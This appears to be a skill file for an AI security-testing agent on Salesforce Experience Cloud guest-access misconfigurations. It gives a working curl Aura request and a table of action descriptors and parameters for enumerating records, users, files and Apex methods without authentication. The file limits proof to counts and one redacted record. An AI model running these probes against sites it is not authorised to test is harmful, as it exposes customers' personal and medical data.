---
name: salesforce
description: "Salesforce Experience Cloud / Communities — guest and low-privilege access to objects through the Aura and GraphQL endpoints, record enumeration, Apex controller exposure and file access"
---

# Salesforce Experience Cloud (Communities)

Public Salesforce sites (`*.force.com`, `*.my.site.com`, `*.my.salesforce-sites.com`,
custom domains with `/s/` paths) expose the **Aura** framework to unauthenticated
guest users. Misconfigured sharing rules and object permissions let guests or
self-registered users read records — customers, cases, contacts, attachments.
This is one of the most consistently paid misconfiguration classes.

## Fingerprint

- Paths `/s/`, `/s/login/`, `/sfsites/aura`, `/aura`, `/s/sfsites/aura`; JS `/auraFW/javascript/<fwuid>/aura_prod.js`; cookies `renderCtx`, `pctrk`, `CookieConsentPolicy`.
- In page source: `"fwuid":"..."`, `"app":"siteforce:communityApp"`, loaded markup `"markup://siteforce:communityApp":"<id>"`.

## The Aura request

```bash
URL=https://target.my.site.com/s/sfsites/aura
CTX='{"mode":"PROD","fwuid":"<fwuid>","app":"siteforce:communityApp","loaded":{"APPLICATION@markup://siteforce:communityApp":"<id>"},"dn":[],"globals":{},"uad":false}'
MSG='{"actions":[{"id":"1;a","descriptor":"serviceComponent://ui.force.components.controllers.hostConfig.HostConfigController/ACTION$getConfigData","callingDescriptor":"UNKNOWN","params":{}}]}'
curl -s "$URL?r=1&ui-force-components-controllers-hostConfig.HostConfig.getConfigData=1" \
  --data-urlencode "message=$MSG" --data-urlencode "aura.context=$CTX" --data-urlencode "aura.token=undefined"
```

Get `fwuid` and the app markup id from the `/s/` page source. `aura.token=undefined`
= guest; for an authenticated test, take the token and cookies from your logged-in
browser session.

## Tests — probe and signal

| Action descriptor | Params | Vulnerable signal |
|---|---|---|
| `HostConfigController/ACTION$getConfigData` | `{}` | `apiNamesToKeyPrefixes` — list of all object names (standard + custom `__c`) visible to the session |
| `serviceComponent://ui.force.components.controllers.lists.selectableListDataProvider.SelectableListDataProviderController/ACTION$getItems` | `{"entityNameOrId":"Account","layoutType":"FULL","pageSize":100,"currentPage":0,"useTimeout":false,"getCount":true,"enableRowActions":false}` | records returned for the guest — data exposure. Iterate objects: `User`, `Contact`, `Account`, `Case`, `Lead`, `Opportunity`, `ContentDocument`, `Attachment`, `Order`, custom `__c` objects |
| `serviceComponent://ui.force.components.controllers.detail.DetailController/ACTION$getRecord` | `{"recordId":"<15/18-char id>","record":null,"inContextOfComponent":"","mode":"VIEW","layoutType":"FULL","defaultFieldValues":null,"navigationLocation":"LIST_VIEW_ROW"}` | full record by id (ids leak in pages, emails, URLs; prefixes from getConfigData) |
| `serviceComponent://ui.search.components.forcesearch.scopedresultsdatasource.ScopedResultsDataProviderController/ACTION$getLookupItems` | `{"scope":"User","term":"a","pageSize":10,...}` | user/employee search for guests |
| `aura://RecordUiController/ACTION$getObjectInfo` | `{"objectApiName":"Case"}` | field-level metadata |
| Custom Apex: `apex://<ClassName>/ACTION$<method>` (names from JS `c:` components and `"descriptor":"apex://` in loaded JS) | method params from the component | Apex methods without `with sharing` / CRUD checks returning data or performing writes |
| `aura://RecordUiController/ACTION$executeGraphQL` | `{"queryInput":{"operationName":"q","query":"query q {uiapi{query{Account{edges{node{Id}} totalCount pageInfo{endCursor hasNextPage}}}}}","variables":{}}}` | counts and records without the 2,000-record limit of `getItems` |
| `serviceComponent://ui.force.components.controllers.lists.listViewPickerDataProvider.ListViewPickerDataProviderController/ACTION$getInitialListViews` | object name | non-empty list views; then open `/s/recordlist/<object>/Default` |
| `serviceComponent://ui.communities.components.aura.components.communitySetup.cmc.CMCAppController/ACTION$getAppBootstrapData` | `{}` | `apiNameToObjectHomeUrls`: object home pages to open and check |
| `apex://applauncher.LoginFormController/ACTION$getIsSelfRegistrationEnabled` | `{}` | self-registration on, even if the login page has no link |
| Files: `/sfc/servlet.shepherd/version/download/<068id>`, `/servlet/servlet.FileDownload?file=<00Pid>` | file content without auth | |
| Self-registration (`/s/login/SelfRegister`) | create a user, rerun all of the above | external user sees other customers' data |

Tooling: loop the objects from `getConfigData` through `getItems` with
`getCount:true`, `pageSize:1`, recording counts only (several actions can share
one POST). Mandiant's open-source AuraInspector automates the same checks.
Sites built on LWR (no `/s/sfsites/aura`) call `/webruntime/` APIs instead: read
the requests the page makes and replay them as guest.

## Real-world patterns

`search_reports(query="salesforce aura guest")`, `query="force.com"`.

## Proof standard

- The Aura request/response for a guest (or self-registered) session returning records of other users/customers. Show **counts and one redacted record**, not bulk data. Name the object and fields (PII? cases with attachments?).
- If an Apex method writes, demonstrate on a record you created.

## Anti-patterns

- Reporting `getConfigData` object lists alone.
- Objects intentionally public (knowledge articles, product catalog).
- Dumping all records; stop at proof.

## Tells from disclosed reports
- **Custom Apex controllers on Experience Cloud sites** allowed switching record ownership and reading attachments with medical records (DoD). Enumerate the aura actions and test record ids from another account.
